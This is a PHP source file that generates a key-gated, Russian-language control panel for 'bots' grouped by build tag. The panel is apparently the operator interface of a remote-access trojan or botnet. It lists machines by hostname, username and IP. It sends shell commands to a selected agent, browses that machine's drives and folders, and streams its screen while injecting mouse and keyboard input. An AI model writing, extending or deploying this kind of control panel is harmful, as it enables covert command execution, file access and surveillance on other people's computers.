<?php
require_once __DIR__ . '/dash_ui.php';

function bot_agent_share_not_found_html(): string {
    if (function_exists('stream_stats_not_found_html')) {
        return stream_stats_not_found_html();
    }
    return '<!DOCTYPE html><html><body style="background:#0a0a0a;color:#ececec;font-family:system-ui;padding:40px"><h1>404</h1><p>Not found</p></body></html>';
}

function bot_agent_share_esc(?string $s): string {
    return htmlspecialchars((string)$s, ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8');
}

function bot_agent_share_gate_html(string $selfPath, bool $bad = false): string {
    $action = bot_agent_share_esc($selfPath);
    $skin = function_exists('dash_ui_guest_skin_css') ? dash_ui_guest_skin_css() : '';
    if ($skin === '' && is_file(__DIR__ . '/dash_ui.php')) {
        require_once __DIR__ . '/dash_ui.php';
        $skin = dash_ui_guest_skin_css();
    }
    ob_start();
    ?>
<!DOCTYPE html>
<html lang="ru">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<meta name="robots" content="noindex,nofollow,noarchive">
<title>Доступ к ботам</title>
<link rel="preconnect" href="https://fonts.googleapis.com">
<link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>
<link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700;800&family=JetBrains+Mono:wght@400;500;600&display=swap" rel="stylesheet">
<style><?= $skin ?></style>
<style>
.ss-gate { position:relative; z-index:1; min-height:100vh; display:flex; align-items:center; justify-content:center; padding:28px 16px }
.ss-gate-card {
  width:min(420px, 100%); padding:28px 24px 24px;
  background:#0c0c0c; border:1px solid rgba(240,200,120,.18); box-shadow:6px 6px 0 #000;
}
.ss-gate-kicker { font-size:10px; font-weight:700; letter-spacing:.14em; text-transform:uppercase; color:#c9a04a; margin-bottom:8px }
.ss-gate-title { font-size:1.35rem; font-weight:800; letter-spacing:-.03em; color:#f0f0f0; margin:0 0 8px }
.ss-gate-hint { color:#9a9488; font-size:13px; line-height:1.45; margin:0 0 18px }
.ss-gate-err { color:#e8a0a0; font-size:12px; margin:0 0 12px }
.ss-gate-card input {
  width:100%; box-sizing:border-box; margin-bottom:12px;
  background:#080808; border:1px solid rgba(240,200,120,.28); color:#f0c878;
  font-family:'JetBrains Mono',monospace; font-size:15px; letter-spacing:.12em;
  padding:12px 14px; outline:none; text-transform:uppercase;
}
.ss-gate-card input:focus { border-color:rgba(240,200,120,.55) }
.ss-gate-card button {
  width:100%; appearance:none; cursor:pointer;
  background:#e4c070; color:#111; border:0; font-weight:700; letter-spacing:.06em; text-transform:uppercase;
  padding:12px 14px; font-family:inherit; font-size:12px;
}
.ss-gate-card button:hover { background:#f0d08a }
</style>
</head>
<body>
<div class="app-bg" aria-hidden="true"><div class="bg-layer bg-base"></div><div class="bg-layer bg-vignette"></div></div>
<div class="ss-gate">
  <form class="ss-gate-card" method="post" action="<?= $action ?>" autocomplete="off">
    <div class="ss-gate-kicker">Боты билда</div>
    <h1 class="ss-gate-title">Ключ доступа</h1>
    <p class="ss-gate-hint">Введи ключ, который выдали вместе со ссылкой.</p>
    <?php if ($bad): ?>
    <p class="ss-gate-err">Неверный ключ</p>
    <?php endif; ?>
    <input type="text" name="key" inputmode="text" spellcheck="false" autocapitalize="characters" placeholder="XXXX-XXXX-XXXX" autofocus>
    <button type="submit">Открыть</button>
  </form>
</div>
</body>
</html>
    <?php
    return (string)ob_get_clean();
}

/** @param array<string,mixed> $d */
function bot_agent_share_workspace_html(string $selfPath, array $d): string {
    $tag = bot_agent_share_esc((string)($d['tag'] ?? ''));
    $self = bot_agent_share_esc($selfPath);
    $boot = json_encode($d, JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES | JSON_HEX_TAG | JSON_HEX_AMP);
    ob_start();
    ?>
<!DOCTYPE html>
<html lang="ru">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<meta name="robots" content="noindex,nofollow,noarchive">
<title><?= $tag ?> · боты</title>
<link rel="preconnect" href="https://fonts.googleapis.com">
<link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>
<link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700;800&family=JetBrains+Mono:wght@400;500;600&display=swap" rel="stylesheet">
<style><?= dash_ui_guest_skin_css() ?></style>
<style>
html, body { height:100%; overflow:hidden }
button, input { font-family:inherit }
.ba-page {
  position:relative; z-index:1; box-sizing:border-box;
  height:100dvh; max-width:1280px; margin:0 auto;
  padding:18px 16px 16px; display:flex; flex-direction:column; min-height:0;
}
.ba-head { display:flex; align-items:flex-end; justify-content:space-between; gap:12px; flex-wrap:wrap; margin-bottom:14px; flex-shrink:0 }
.ba-kicker { font-size:10px; font-weight:700; letter-spacing:.14em; text-transform:uppercase; color:#c9a04a; margin-bottom:6px }
.ba-title { font-size:1.45rem; font-weight:800; letter-spacing:-.03em; color:#f0f0f0; margin:0 }
.ba-meta { font-family:'JetBrains Mono',monospace; font-size:12px; color:#9a9488 }
.ba-work {
  flex:1 1 auto; min-height:0;
  display:grid; grid-template-columns:minmax(220px,280px) minmax(0,1fr);
  grid-template-rows:minmax(0,1fr); gap:12px; overflow:hidden;
}
@media (max-width:860px) { .ba-work { grid-template-columns:1fr; grid-template-rows:minmax(140px,28%) minmax(0,1fr) } }
.ba-side, .ba-term {
  background:#0c0c0c; border:1px solid rgba(240,200,120,.18); border-radius:14px;
  box-shadow:0 10px 28px rgba(0,0,0,.35);
  display:flex; flex-direction:column; min-height:0; height:100%; max-height:100%; overflow:hidden;
}
.ba-side-h, .ba-term-h {
  padding:10px 14px; border-bottom:1px solid rgba(240,200,120,.14);
  font-size:12px; color:#cfc8bc; display:flex; justify-content:space-between; align-items:center; gap:8px;
  flex-shrink:0; background:#0a0a0a;
}
.ba-list { flex:1 1 auto; min-height:0; overflow:auto; padding:8px }
.ba-card {
  position:relative; padding:10px 12px 10px 14px; margin-bottom:6px; cursor:pointer;
  border:1px solid rgba(240,200,120,.16); background:#0a0a0a; border-radius:10px;
}
.ba-card::before {
  content:''; position:absolute; left:0; top:0; bottom:0; width:3px; border-radius:10px 0 0 10px;
  background:#555;
}
.ba-card:hover { border-color:rgba(240,200,120,.38) }
.ba-card.is-on { border-color:rgba(240,200,120,.5); background:#10100c }
.ba-card.is-on::before { background:#f0c878 }
.ba-name { font-size:13px; font-weight:600; color:#eeeae2 }
.ba-sub { margin-top:3px; font-size:11px; color:#7a7468; font-family:'JetBrains Mono',monospace }
.ba-dot { margin-top:4px; font-size:10px; letter-spacing:.04em; text-transform:uppercase }
.ba-dot.is-on { color:#e4c070 } .ba-dot.is-off { color:#7a7468 }
.ba-empty { padding:28px 16px; color:#7a7468; font-size:13px; text-align:center }
.bot-session-tabs {
  display:flex; gap:0; flex-shrink:0;
  border-bottom:1px solid rgba(240,200,120,.14); background:#0a0a0a;
}
.bot-session-tab {
  appearance:none; background:transparent; border:0;
  color:#888; font:inherit; font-size:11px; letter-spacing:.4px; text-transform:uppercase;
  padding:8px 14px; cursor:pointer; border-bottom:2px solid transparent;
}
.bot-session-tab:hover { color:#e4c070 }
.bot-session-tab.is-on { color:#e4c070; border-bottom-color:#e4c070 }
.bot-pane { display:none; flex-direction:column; flex:1 1 auto; min-height:0; overflow:hidden }
.bot-pane.is-on { display:flex }
.ba-log, .bot-term-log {
  flex:1 1 auto; min-height:0; margin:0; padding:12px 14px;
  overflow:auto; overscroll-behavior:contain; background:#070707;
  color:#c9e4a3; font:12px/1.5 'JetBrains Mono',monospace;
  white-space:pre-wrap; word-break:break-word;
  scrollbar-width:thin; scrollbar-color:rgba(240,200,120,.35) #0a0a0a;
}
.ba-form, .bot-term-form {
  display:flex; align-items:center; gap:8px; flex-shrink:0;
  border-top:1px solid rgba(240,200,120,.14); padding:8px 12px; background:#0a0a0a;
}
.bot-term-ps { color:#f0c878; font-family:'JetBrains Mono',monospace; font-size:14px }
.ba-form input, .bot-term-form input {
  flex:1; min-width:0; background:transparent; border:0; outline:none; color:#e8d5a3;
  font-family:'JetBrains Mono',monospace; font-size:13px; min-height:28px;
}
.ba-form input:disabled, .bot-term-form input:disabled { opacity:.4 }
.ba-form button, .btn-primary {
  appearance:none; border:0; background:#e4c070; color:#111; font-weight:700;
  font-size:11px; letter-spacing:.06em; text-transform:uppercase;
  padding:8px 12px; cursor:pointer; flex-shrink:0; border-radius:8px;
}
.ba-form button:disabled, .btn-primary:disabled, .copy-btn:disabled { opacity:.4; cursor:default }
.btn-primary:hover:not(:disabled) { background:#f0d08a }
.copy-btn {
  appearance:none; background:#111; color:#c9b48a; cursor:pointer;
  border:1px solid rgba(240,200,120,.22); border-radius:8px;
  font:inherit; font-size:11px; letter-spacing:.04em; text-transform:uppercase;
  padding:7px 12px;
}
.copy-btn:hover:not(:disabled) { border-color:#e4c070; color:#e4c070 }
.bot-fs-iconbtn {
  appearance:none; width:32px; height:32px; padding:0; flex-shrink:0;
  display:inline-flex; align-items:center; justify-content:center;
  background:#0a0a0a; color:#c9a04a;
  border:1px solid rgba(240,200,120,.22); border-radius:8px; cursor:pointer;
}
.bot-fs-iconbtn:hover:not(:disabled) { color:#e4c070; border-color:rgba(240,200,120,.5) }
.bot-fs-iconbtn:disabled { opacity:.35; cursor:default }
.bot-fs-bar {
  display:flex; align-items:center; gap:8px; flex-shrink:0;
  padding:8px 10px; border-bottom:1px solid rgba(240,200,120,.12); background:#0a0a0a;
}
.bot-fs-crumbs { display:flex; align-items:center; gap:2px; flex:1; min-width:0; overflow:hidden }
.bot-fs-crumb {
  appearance:none; background:transparent; border:0; color:#aaa;
  font:inherit; font-size:12px; font-family:'JetBrains Mono',monospace;
  padding:4px 6px; cursor:pointer; border-radius:8px; max-width:140px;
  overflow:hidden; text-overflow:ellipsis; white-space:nowrap;
}
.bot-fs-crumb:hover { color:#e4c070; background:rgba(240,200,120,.08) }
.bot-fs-crumb.is-on { color:#e4c070 }
.bot-fs-sep { color:#555; font-size:11px; flex-shrink:0 }
.bot-fs-bar input {
  width:28%; min-width:92px; max-width:220px; flex:0 0 auto;
  background:#070707; border:1px solid rgba(240,200,120,.18);
  color:#e8d5a3; font-family:'JetBrains Mono',monospace; font-size:12px;
  padding:6px 8px; outline:none; border-radius:8px;
}
.bot-fs-bar input:disabled { opacity:.45 }
.bot-fs-list { flex:1 1 auto; min-height:0; overflow:auto; padding:6px 4px }
.bot-fs-idle { padding:28px 16px; text-align:center; color:#666; font-size:12px }
.bot-fs-row {
  display:flex; align-items:center; gap:10px;
  padding:8px 12px; margin:0 4px; cursor:pointer; font-size:13px; color:#ddd; border-radius:8px;
}
.bot-fs-row:hover { background:rgba(240,200,120,.08) }
.bot-fs-row.is-on { background:rgba(240,200,120,.14); color:#f3e6c4 }
.bot-fs-ico { width:18px; height:18px; flex-shrink:0; color:#e4c070; display:inline-flex; align-items:center; justify-content:center }
.bot-fs-ico svg { width:16px; height:16px; display:block }
.bot-fs-name { flex:1; min-width:0; overflow:hidden; text-overflow:ellipsis; white-space:nowrap }
.bot-fs-size { color:#666; font-family:'JetBrains Mono',monospace; font-size:11px; flex-shrink:0 }
.bot-rd-toolbar {
  display:flex; align-items:center; gap:10px; flex-shrink:0;
  padding:8px 10px; border-bottom:1px solid rgba(240,200,120,.12); background:#0a0a0a;
}
.bot-rd-viewonly {
  display:inline-flex; align-items:center; gap:6px; margin-left:auto;
  font-size:11px; color:#888; cursor:pointer; user-select:none; white-space:nowrap;
}
.bot-rd-viewonly input { accent-color:#e4c070 }
.bot-rd-stage {
  flex:1 1 auto; min-height:0; position:relative; background:#050505; outline:none;
  display:flex; align-items:center; justify-content:center; overflow:hidden; cursor:crosshair;
}
.bot-rd-stage img {
  width:100%; height:100%; object-fit:contain; user-select:none; pointer-events:none; display:none;
}
.bot-rd-stage.has-frame img { display:block }
.bot-rd-empty { position:absolute; color:#666; font-size:12px; pointer-events:none }
.bot-rd-stage:fullscreen, .bot-rd-stage:-webkit-full-screen { background:#000; width:100vw; height:100vh }
@media (max-width:720px) { .bot-fs-bar input { display:none } }
</style>
</head>
<body>
<div class="app-bg" aria-hidden="true"><div class="bg-layer bg-base"></div><div class="bg-layer bg-vignette"></div></div>
<div class="ba-page">
  <header class="ba-head">
    <div>
      <div class="ba-kicker">Боты билда</div>
      <h1 class="ba-title" id="baTitle"><?= $tag ?></h1>
    </div>
    <div class="ba-meta" id="baMeta">—</div>
  </header>
  <div class="ba-work">
    <aside class="ba-side">
      <div class="ba-side-h"><span>Боты</span><span id="baCnt">0</span></div>
      <div class="ba-list" id="baList"></div>
    </aside>
    <section class="ba-term bot-session">
      <div class="ba-term-h" id="baTermHead">Выбери бота</div>
      <div class="bot-session-tabs">
        <button type="button" class="bot-session-tab is-on" data-pane="term" onclick="pane('term', this)">Консоль</button>
        <button type="button" class="bot-session-tab" data-pane="fs" onclick="pane('fs', this)">Проводник</button>
        <button type="button" class="bot-session-tab" data-pane="rd" onclick="pane('rd', this)">Экран</button>
      </div>
      <div class="bot-pane is-on" data-pane="term">
        <pre class="ba-log bot-term-log" id="baLog"></pre>
        <form class="ba-form bot-term-form" id="baForm">
          <span class="bot-term-ps">›</span>
          <input type="text" id="baInput" autocomplete="off" spellcheck="false" placeholder="команда" disabled>
          <button type="submit" id="baSend" disabled>Send</button>
        </form>
      </div>
      <div class="bot-pane" data-pane="fs">
        <div class="bot-fs-bar">
          <button type="button" class="bot-fs-iconbtn" id="baFsUp" onclick="fsUp()" disabled title="..">
            <svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.2" stroke-linecap="round" stroke-linejoin="round"><path d="M12 19V5"/><path d="M5 12l7-7 7 7"/></svg>
          </button>
          <div class="bot-fs-crumbs" id="baFsCrumbs"></div>
          <input type="text" id="baFsPath" spellcheck="false" autocomplete="off" disabled onkeydown="if(event.key==='Enter'){event.preventDefault();fsGo(this.value)}">
          <button type="button" class="bot-fs-iconbtn" id="baFsRefresh" onclick="fsReload()" disabled>
            <svg width="13" height="13" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.2" stroke-linecap="round"><path d="M3 12a9 9 0 0 1 15-6.7L21 8"/><path d="M21 3v5h-5"/><path d="M21 12a9 9 0 0 1-15 6.7L3 16"/><path d="M3 21v-5h5"/></svg>
          </button>
        </div>
        <div class="bot-fs-list" id="baFsList"><div class="bot-fs-idle">Выбери бота</div></div>
      </div>
      <div class="bot-pane" data-pane="rd">
        <div class="bot-rd-toolbar">
          <button type="button" class="btn-primary btn-accent" id="baRdToggle" onclick="toggleRd()" disabled>Смотреть</button>
          <button type="button" class="copy-btn" id="baRdFs" onclick="toggleRdFs()" disabled>На весь экран</button>
          <label class="bot-rd-viewonly"><input type="checkbox" id="baRdViewOnly"><span>Только просмотр</span></label>
        </div>
        <div class="bot-rd-stage" id="baRdStage" tabindex="0">
          <img id="baRdImg" alt="" draggable="false">
          <div class="bot-rd-empty" id="baRdEmpty">Нажми «Смотреть»</div>
        </div>
      </div>
    </section>
  </div>
</div>
<script>
const SELF = <?= json_encode($selfPath, JSON_UNESCAPED_SLASHES) ?>;
let state = <?= $boot ?: '{}' ?>;
let sel = '';
let paneName = 'term';
let fsPath = '*';
let rdOn = false, rdPump = 0, rdTimer = null, rdBlob = '', rdMoveAt = 0, rdMeta = null;
const esc = (s) => String(s ?? '').replace(/[&<>"']/g, (c) => ({'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;'}[c]));
function setCan(on) {
  ['baInput','baSend','baFsUp','baFsRefresh','baFsPath','baRdToggle','baRdFs'].forEach((id) => {
    const el = document.getElementById(id);
    if (el) el.disabled = !on;
  });
}
function paint(d) {
  state = d || state;
  const agents = state.agents || [];
  const on = agents.filter(a => +a.online).length;
  document.getElementById('baTitle').textContent = state.tag || '';
  document.getElementById('baMeta').textContent = on + ' online · ' + agents.length;
  document.getElementById('baCnt').textContent = String(agents.length);
  const list = document.getElementById('baList');
  if (!agents.length) {
    list.innerHTML = '<div class="ba-empty">Пока нет ботов с этим билдом</div>';
  } else {
    list.innerHTML = agents.map(a => {
      const id = String(a.id || '');
      const shortId = id.length > 6 ? id.slice(-6) : id;
      const name = (a.hostname || 'bot') + (a.username ? ' · ' + a.username : '') + (shortId ? ' · #' + shortId : '');
      const live = +a.online === 1;
      return `<div class="ba-card${id===sel?' is-on':''}" data-id="${esc(id)}" onclick="pick('${esc(id)}')">
        <div class="ba-name">${esc(name)}</div>
        <div class="ba-sub">${esc(a.ip||'—')} · ${esc(a.os||'')}</div>
        <div class="ba-dot ${live?'is-on':'is-off'}">${live?'online':'offline'}</div>
      </div>`;
    }).join('');
  }
  const row = agents.find(a => String(a.id) === sel);
  const head = document.getElementById('baTermHead');
  if (!row) {
    head.textContent = 'Выбери бота';
    setCan(false);
  } else {
    head.textContent = (row.hostname || 'bot') + (+row.online ? ' · online' : ' · offline');
    setCan(true);
  }
  if (sel) {
    paintJobs(state.jobs || []);
    applyFsJobs(state.jobs || []);
  }
}
function paintJobs(jobs) {
  const log = document.getElementById('baLog');
  const atBottom = log.scrollHeight - log.scrollTop - log.clientHeight < 40;
  const shell = (jobs || []).filter(j => !String(j.command||'').trim().startsWith('{'));
  log.textContent = shell.map(j => {
    let b = '> ' + (j.command || '') + '\n';
    if (j.status === 'done') b += (j.output || '') + (String(j.output||'').endsWith('\n') ? '' : '\n');
    else b += '…\n';
    return b;
  }).join('\n');
  if (atBottom) log.scrollTop = log.scrollHeight;
}
function parseCtl(cmd) { try { return JSON.parse(String(cmd||'')); } catch(_) { return null; } }
async function post(action, extra) {
  const fd = new FormData();
  fd.append('action', action);
  Object.entries(extra || {}).forEach(([k,v]) => fd.append(k, v));
  return fetch(SELF, { method: 'POST', body: fd, credentials: 'same-origin' });
}
async function execJson(payload) {
  if (!sel) return;
  await post('exec', { agent: sel, command: JSON.stringify(payload) });
  pull();
}
function pane(name, btn) {
  paneName = name;
  document.querySelectorAll('.bot-session-tab').forEach(el => el.classList.toggle('is-on', el.getAttribute('data-pane') === name));
  document.querySelectorAll('.bot-pane').forEach(el => el.classList.toggle('is-on', el.getAttribute('data-pane') === name));
  if (name === 'fs' && sel) fsReload();
  if (name !== 'rd') stopRd(true);
  if (btn) btn.blur();
}
function joinFs(dir, name) {
  if (!dir || dir === '*') return name;
  const slash = dir.includes('/') && !dir.includes('\\') ? '/' : '\\';
  if (dir.endsWith('\\') || dir.endsWith('/')) return dir + name;
  return dir + slash + name;
}
function parentFs(path) {
  if (!path || path === '*') return '*';
  const norm = path.replace(/[\\/]+$/, '');
  if (/^[A-Za-z]:$/.test(norm)) return '*';
  const idx = Math.max(norm.lastIndexOf('\\'), norm.lastIndexOf('/'));
  if (idx <= 0) return '*';
  if (idx === 2 && norm[1] === ':') return norm.slice(0, 3);
  return norm.slice(0, idx);
}
function fsIcon(kind) {
  if (kind === 'drive') return '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8"><rect x="3" y="6" width="18" height="12" rx="2"/><path d="M7 15h.01M11 15h4"/></svg>';
  if (kind === 'dir') return '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8"><path d="M3 7h6l2 2h10v10H3z"/><path d="M3 7V5h6l2 2"/></svg>';
  return '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8"><path d="M7 3h7l5 5v13H7z"/><path d="M14 3v5h5"/></svg>';
}
function fsCrumbs(path) {
  const items = [{ label: 'Диски', path: '*' }];
  if (path && path !== '*') {
    if (path.includes('\\') || /^[A-Za-z]:/.test(path)) {
      const segs = path.replace(/[\\/]+$/, '').split('\\').filter(Boolean);
      let acc = '';
      segs.forEach((s, i) => {
        acc = (i === 0 && /^[A-Za-z]:$/.test(s)) ? (s + '\\') : (acc.endsWith('\\') ? acc + s : acc + '\\' + s);
        items.push({ label: s, path: acc });
      });
    } else {
      let acc = '';
      path.split('/').filter(Boolean).forEach((s) => { acc += '/' + s; items.push({ label: s, path: acc }); });
    }
  }
  const el = document.getElementById('baFsCrumbs');
  el.innerHTML = items.map((it, i) => {
    const last = i === items.length - 1;
    const crumb = `<button type="button" class="bot-fs-crumb${last?' is-on':''}" data-path="${esc(it.path)}">${esc(it.label)}</button>`;
    return i ? `<span class="bot-fs-sep">/</span>${crumb}` : crumb;
  }).join('');
}
function renderFs(data) {
  const list = document.getElementById('baFsList');
  const pathEl = document.getElementById('baFsPath');
  if (!data || !data.ok) { list.innerHTML = '<div class="bot-fs-idle">Не удалось открыть путь</div>'; return; }
  fsPath = data.path || '*';
  fsCrumbs(fsPath);
  if (pathEl && document.activeElement !== pathEl) pathEl.value = fsPath === '*' ? '' : fsPath;
  const rows = data.entries || [];
  if (!rows.length) { list.innerHTML = '<div class="bot-fs-idle">Папка пуста</div>'; return; }
  const root = !fsPath || fsPath === '*';
  list.innerHTML = rows.map(e => {
    const dir = +e.d === 1;
    const name = String(e.n || '');
    const kind = (!fsPath || fsPath === '*' || (/^[A-Za-z]:\\?$/.test(name) && dir)) ? 'drive' : (dir ? 'dir' : 'file');
    const sz = dir || root ? '' : ((+e.s < 1024) ? ((+e.s||0) ? e.s + ' B' : '') : (+e.s < 1048576 ? ((e.s/1024).toFixed(0)+' KB') : ((e.s/1048576).toFixed(1)+' MB')));
    return `<div class="bot-fs-row" data-dir="${dir?1:0}" data-name="${esc(name)}"><span class="bot-fs-ico">${fsIcon(kind)}</span><span class="bot-fs-name">${esc(name)}</span><span class="bot-fs-size">${esc(sz)}</span></div>`;
  }).join('');
}
function applyFsJobs(jobs) {
  const done = (jobs || []).filter(j => j.status === 'done' && String(j.command||'').trim().startsWith('{'));
  for (let i = done.length - 1; i >= 0; i--) {
    const cmd = parseCtl(done[i].command);
    let out = null;
    try { out = JSON.parse(String(done[i].output || '')); } catch (_) { continue; }
    if (cmd && out && cmd.op === 'fs.list' && out.op === 'fs.list') { renderFs(out); return; }
  }
}
function fsGo(path) {
  document.getElementById('baFsList').innerHTML = '<div class="bot-fs-idle">Жду ответ агента…</div>';
  execJson({ op: 'fs.list', path: String(path || '').trim() || '*' });
}
function fsReload() { fsGo(fsPath || '*'); }
function fsUp() { fsGo(parentFs(fsPath || '')); }
async function pull() {
  const q = sel ? ('?format=json&agent=' + encodeURIComponent(sel)) : '?format=json';
  const res = await fetch(SELF + q, { credentials: 'same-origin' });
  const data = await res.json();
  if (data && data.ok) paint(data);
}
function pick(id) {
  if (sel && sel !== id) stopRd(true);
  sel = id;
  fsPath = '*';
  if (paneName === 'fs') fsReload();
  else pull();
}
document.getElementById('baForm').addEventListener('submit', async (e) => {
  e.preventDefault();
  const inp = document.getElementById('baInput');
  const cmd = (inp.value || '').trim();
  if (!sel || !cmd) return;
  inp.value = '';
  await post('exec', { agent: sel, command: cmd });
  pull();
});
document.getElementById('baFsList').addEventListener('click', (ev) => {
  const row = ev.target.closest('.bot-fs-row');
  if (!row) return;
  document.querySelectorAll('.bot-fs-row').forEach(r => r.classList.toggle('is-on', r === row));
  if (+row.getAttribute('data-dir') === 1) fsGo(joinFs(fsPath || '', row.getAttribute('data-name') || ''));
});
document.getElementById('baFsCrumbs').addEventListener('click', (ev) => {
  const btn = ev.target.closest('.bot-fs-crumb');
  if (btn) fsGo(btn.getAttribute('data-path') || '*');
});
function rdQ() { return document.fullscreenElement === document.getElementById('baRdStage') ? 2 : 1; }
async function rdWatch(q) {
  if (!sel) return;
  await post('rd_watch', { agent: sel, q: String(q) });
}
function rdSend(ev) {
  if (!sel || !rdOn || !ev || document.getElementById('baRdViewOnly')?.checked) return;
  post('rd_input', { agent: sel, ev });
}
function toggleRd() { rdOn ? stopRd() : startRd(); }
function startRd() {
  rdOn = true;
  document.getElementById('baRdToggle').textContent = 'Стоп';
  document.getElementById('baRdStage').focus();
  rdWatch(rdQ());
  if (rdTimer) clearInterval(rdTimer);
  rdTimer = setInterval(() => { if (rdOn) rdWatch(rdQ()); }, 2500);
  const gen = ++rdPump;
  (async function loop() {
    const img = document.getElementById('baRdImg');
    const stage = document.getElementById('baRdStage');
    while (rdOn && gen === rdPump && sel) {
      try {
        const res = await fetch(SELF + '?rd=1&agent=' + encodeURIComponent(sel) + '&t=' + Date.now(), { credentials: 'same-origin' });
        if (res.status === 200) {
          const sw = parseInt(res.headers.get('X-Rd-SW') || '0', 10);
          const sh = parseInt(res.headers.get('X-Rd-SH') || '0', 10);
          const w = parseInt(res.headers.get('X-Rd-W') || '0', 10);
          const h = parseInt(res.headers.get('X-Rd-H') || '0', 10);
          if (sw && sh) rdMeta = { w, h, sw, sh };
          const url = URL.createObjectURL(await res.blob());
          const prev = rdBlob; rdBlob = url;
          if (img) img.src = url;
          if (stage) stage.classList.add('has-frame');
          if (prev) URL.revokeObjectURL(prev);
        }
      } catch (_) {}
      await new Promise(r => setTimeout(r, 40));
    }
  })();
}
function stopRd(silent) {
  rdOn = false; rdPump++;
  if (rdTimer) { clearInterval(rdTimer); rdTimer = null; }
  const btn = document.getElementById('baRdToggle');
  if (btn) btn.textContent = 'Смотреть';
  if (sel && !silent) rdWatch(0);
  const stage = document.getElementById('baRdStage');
  if (stage && document.fullscreenElement === stage) document.exitFullscreen?.();
}
function toggleRdFs() {
  const stage = document.getElementById('baRdStage');
  if (!stage) return;
  if (!rdOn) startRd();
  if (document.fullscreenElement === stage) document.exitFullscreen?.();
  else stage.requestFullscreen?.();
}
function mapRd(ev) {
  const img = document.getElementById('baRdImg');
  if (!img || !rdMeta || !img.naturalWidth) return null;
  const r = img.getBoundingClientRect();
  const scale = Math.min(r.width / img.naturalWidth, r.height / img.naturalHeight);
  const dw = img.naturalWidth * scale, dh = img.naturalHeight * scale;
  const ix = (ev.clientX - (r.left + (r.width - dw) / 2)) / scale;
  const iy = (ev.clientY - (r.top + (r.height - dh) / 2)) / scale;
  if (ix < 0 || iy < 0 || ix > img.naturalWidth || iy > img.naturalHeight) return null;
  return { x: Math.round(ix / img.naturalWidth * (rdMeta.sw || img.naturalWidth)), y: Math.round(iy / img.naturalHeight * (rdMeta.sh || img.naturalHeight)) };
}
function rdVk(ev) {
  const map = { Backspace:8, Tab:9, Enter:13, Shift:16, Control:17, Alt:18, Escape:27, Space:32, PageUp:33, PageDown:34, End:35, Home:36, ArrowLeft:37, ArrowUp:38, ArrowRight:39, ArrowDown:40, Insert:45, Delete:46 };
  if (map[ev.key] != null) return map[ev.key];
  if (ev.key && ev.key.length === 1) { const c = ev.key.toUpperCase().charCodeAt(0); if ((c>=65&&c<=90)||(c>=48&&c<=57)) return c; }
  if (ev.key && /^F([1-9]|1[0-2])$/.test(ev.key)) return 111 + parseInt(ev.key.slice(1), 10);
  return ev.keyCode || 0;
}
const stage = document.getElementById('baRdStage');
stage.addEventListener('mousemove', (ev) => {
  if (!rdOn) return;
  const now = Date.now(); if (now - rdMoveAt < 20) return; rdMoveAt = now;
  const pt = mapRd(ev); if (pt) rdSend(`m,${pt.x},${pt.y}`);
});
stage.addEventListener('mousedown', (ev) => {
  if (!rdOn) return; ev.preventDefault(); stage.focus();
  const pt = mapRd(ev); if (!pt) return;
  rdSend(`c,${pt.x},${pt.y},${ev.button===2?2:(ev.button===1?3:1)},1`);
});
stage.addEventListener('mouseup', (ev) => {
  if (!rdOn) return; ev.preventDefault();
  const pt = mapRd(ev); if (!pt) return;
  rdSend(`c,${pt.x},${pt.y},${ev.button===2?2:(ev.button===1?3:1)},0`);
});
stage.addEventListener('wheel', (ev) => { if (!rdOn) return; ev.preventDefault(); rdSend(`w,${Math.max(-360, Math.min(360, Math.round(-ev.deltaY)))}`); }, { passive: false });
stage.addEventListener('contextmenu', (ev) => ev.preventDefault());
stage.addEventListener('keydown', (ev) => {
  if (!rdOn) return;
  if (ev.key === 'Tab' || ev.key.startsWith('F') || ev.ctrlKey || ev.altKey || ev.metaKey) ev.preventDefault();
  const vk = rdVk(ev); if (vk) rdSend(`k,${vk},1`);
});
stage.addEventListener('keyup', (ev) => { if (!rdOn) return; const vk = rdVk(ev); if (vk) rdSend(`k,${vk},0`); });
paint(state);
setInterval(pull, 3000);
</script>
</body>
</html>
    <?php
    return (string)ob_get_clean();
}
